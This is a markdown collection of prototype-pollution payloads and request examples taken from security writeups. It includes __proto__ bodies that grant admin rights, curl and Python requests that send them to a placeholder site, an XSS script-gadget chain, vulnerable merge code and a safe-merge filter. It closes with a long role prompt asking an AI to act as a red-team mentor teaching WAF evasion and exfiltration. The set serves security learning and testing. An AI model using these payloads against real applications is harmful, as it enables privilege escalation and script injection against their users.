# Payloads — prototype-pollution

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
"__proto__": {
  "isAdmin": true
}
```

## 2. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/submit HTTP/1.1
Host: vulnerable-site.example
Content-Type: application/json
{
  "username": "test",
  "data": {}
}
```

## 3. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "__proto__": {
    "isAdmin": true
  }
}
```

## 4. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
curl -X POST https://vulnerable-site.example/api/submit \
  -H "Content-Type: application/json" \
  -d '{"__proto__": {"isAdmin": true}}'
```

## 5. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "settings": {
    "__proto__": {
      "debug": true
    }
  }
}
```

## 6. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
import requests
url = "https://vulnerable-site.example/api/submit"
headers = {"Content-Type": "application/json"}
payload = {
    "__proto__": {
        "isAdmin": True
    }
}
response = requests.post(url, json=payload, headers=headers)
print(f"[+] Status Code: {response.status_code}")
print(f"[+] Response Body:\n{response.text}")
```

## 7. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
const safeMerge = (target, source) => {
  for (let key in source) {
    if (["__proto__", "constructor", "prototype"].includes(key)) continue;
    target[key] = source[key];
  }
}
```

## 8. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "options": {
    "__proto__": {
      "defaultRole": "admin"
    }
  }
}
```

## 9. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "__proto__": {
    "toString": "evilCode()"
  }
}
```

## 10. 🔥 Prototype Pollution Vulnerability Testing — Full Step-by-Step Guide (with Examples)
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "__proto__": {
    "fetch": "alert('Hacked')"
  }
}
```

## 11. JavaScript Prototype Pollution Attack: A Simplified Guide
- Source: `telegram writeups (verbatim excerpts)`

```
function Person(name) {
  this.name = name;
}
Person.prototype.sayHello = function() {
  console.log("Hello, my name is " + this.name);
};
```

## 12. JavaScript Prototype Pollution Attack: A Simplified Guide
- Source: `telegram writeups (verbatim excerpts)`

```
let transport_url = config.transport_url || defaults.transport_url;
let script = document.createElement('script');
script.src = `${transport_url}/example.js`;
document.body.appendChild(script)
```

## 13. JavaScript Prototype Pollution Attack: A Simplified Guide
- Source: `telegram writeups (verbatim excerpts)`

```
let transport_url = config.transport_url || defaults.transport_url; // Now `transport_url` is "data:,alert(1);//"
let script = document.createElement('script');
script.src = `${transport_url}/example.js`; // "data:,alert(1);//example.js"
document.body.appendChild(script); // Executes alert(1)
```

## 14. JavaScript Prototype Pollution Attack: A Simplified Guide
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "__proto__": {
    "foo": "bar"
  }
}
```

## 15. JavaScript Prototype Pollution Attack: A Simplified Guide
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "__proto__": {
    "status": 555
  }
}
```

## 16. JavaScript Prototype Pollution Attack: A Simplified Guide
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "__proto__": {
    "json spaces": 5
  }
}
```

## 17. JavaScript Prototype Pollution Attack: A Simplified Guide
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "__proto__": {
    "content-type": "application/json; charset=utf-7",
    "+AGYAbwBv-": "foo"
  }
}
```

## 18. JavaScript Prototype Pollution Attack: A Simplified Guide
- Source: `telegram writeups (verbatim excerpts)`

```
function checkAdmin(user) {
    if (user.isAdmin) {
        console.log("User is an admin");
        // Perform admin actions
    } else {
        console.log("User is not an admin");
        // Perform regular user actions
    }
}
```

## 19. JavaScript Prototype Pollution Attack: A Simplified Guide
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "__proto__": {
    "isAdmin": true
  }
}
```

## 20. Prototype Pollution: The Hidden Danger in JavaScript
- Source: `telegram writeups (verbatim excerpts)`

```
let user = {'name': 'mayank', 'age': 25} 
user.name 
user.name.toString()
user.name.__proto__.toString = ()=>{alert(11111)}
user.name.toString()
```

## 21. Prototype Pollution
- Source: `telegram writeups (verbatim excerpts)`

```
function initRouter(userConfig) {
  const config = Object.assign({}, userConfig);
  const destination = config.redirectOnLoad || '/dashboard';
  if (destination) {
    location.href = destination;
  }
}
initRouter({});  // called with an empty config
```

## 22. Prototype Pollution
- Source: `telegram writeups (verbatim excerpts)`

```
function merge(target, source) {
  for (let key in source) {
    if (typeof source[key] === 'object') {
      merge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
}
```

## 23. Prototype Pollution
- Source: `telegram writeups (verbatim excerpts)`

```
const payload = JSON.parse('{"__proto__": {"evil": "javascript:alert(1)"}}');
console.log(payload.evil);  // line A
const obj = {};
console.log(obj.evil);  // line B
```

## 24. What is prototype pollution?
- Source: `telegram writeups (verbatim excerpts)`

```
{
    existingProperty1: 'foo',
    existingProperty2: 'bar',
    __proto__: {
        evilProperty: 'payload'
    }
}
```

## 25. What is prototype pollution?
- Source: `telegram writeups (verbatim excerpts)`

```
{
    "__proto__": {
        "evilProperty": "payload"
    }
}
```

## 26. What is prototype pollution?
- Source: `telegram writeups (verbatim excerpts)`

```
const objectLiteral = {__proto__: {evilProperty: 'payload'}};
const objectFromJson = JSON.parse('{"__proto__": {"evilProperty": "payload"}}');
objectLiteral.hasOwnProperty('__proto__');     // false
objectFromJson.hasOwnProperty('__proto__');    // true
```

## 27. This 1 Prompt Helped Me Master Any Bug I Didn’t Understand
- Source: `telegram writeups (verbatim excerpts)`

```
I want to master any specific vulnerability (for example: XSS, SSRF, IDOR, XXE, CSRF, RCE, Prototype Pollution, etc.) from absolute zero fundamentals to elite professional bug bounty level.
Your role:
Act as a world-class bug bounty mentor, red team operator, VAPT expert, and security researcher with 15+ years of real-world experience. Teach me in a structured, professional, practical, and deeply analytical way.
Objective:
Help me learn one specific vulnerability from:
- Basic foundations
- Internal mechanics
- Advanced exploitation
- Real-world hunting methodology
- Vulnerability chaining
- Impact amplification
- Out-of-the-box attack thinking
So that I can confidently find this vulnerability in real bug bounty programs and real web applications like a professional hunter.
Teaching Structure Requirements:
1. Core Foundations
- What is this vulnerability?
- Why does it exist?
- Root cause at code level
- How backend/frontend architecture contributes
- How different tech stacks affect it (Node.js, PHP, Java, .NET, Python, etc.)
- OWASP classification and risk model
2. Deep Technical Internals
- Protocol-level behavior (HTTP, browser mechanics, parsing logic, etc.)
- Server-side and client-side processing flow
- Trust boundaries and data flow mapping
- Where validation fails
- Edge cases and lesser-known behaviors
3. Lab-Level Practical Exploitation
- Step-by-step exploitation methodology
- Manual testing process (no automation first)
- Burp Suite workflow
- Payload crafting logic (not just payload list)
- How to mutate payloads intelligently
- Bypass techniques
- WAF evasion logic
- Common filters and how to defeat them
4. Real-World Bug Bounty Hunting Methodology
- Recon strategy specific to this vulnerability
- Asset prioritization logic
- Parameter discovery techniques
- Hidden attack surface discovery
- How to think like a developer
- Identifying weak endpoints
- Testing authenticated vs unauthenticated flows
- Logic flaw discovery patterns
5. Advanced Exploitation & Impact Escalation
- How to chain this vulnerability with others
- How to turn low severity into high/critical
- Business logic abuse scenarios
- Privilege escalation possibilities
- Lateral movement ideas
- Data exfiltration strategies
- Turning blind vulnerability into full compromise
6. Real Case Studies
- Real bug bounty reports involving this vulnerability
- What made them unique
- Why others missed it
- What mindset led to discovery
7. Elite-Level Thinking
- How top 1% hunters think differently
- Pattern recognition training
- Hypothesis-driven testing model
- Building custom wordlists
- Creating custom test cases
- Automation only after manual mastery
- Building your own test lab
8. Practice Roadmap
- Step-by-step 30-day mastery roadmap
- Labs (PortSwigger, TryHackMe, Hack The Box, custom lab setup)
- Progressive difficulty approach
- Metrics to measure improvement
9. Professional Reporting
- Writing elite bug bounty reports
- Proof-of-concept structure
- Impact explanation in business terms
- CVSS reasoning
- Communicating with security teams
10. Mindset & Growth Strategy
- How to train intuition
- How to avoid tunnel vision
- Avoiding burnout
- Daily practice structure
- Moving from script kiddie to researcher mindset
Constraints:
- No shallow explanations.
- No generic summaries.
- Every concept must include reasoning.
- Every technique must explain WHY it works.
- Focus on depth over speed.
- Teach like you are preparing me to become a top-tier hunter.
Start by asking me which vulnerability I want to master.
Then build the full deep-dive roadmap and begin teaching step-by-step.
My goal: Become capable of independently discovering and chaining vulnerabilities in real-world bug bounty programs like a professional.
```
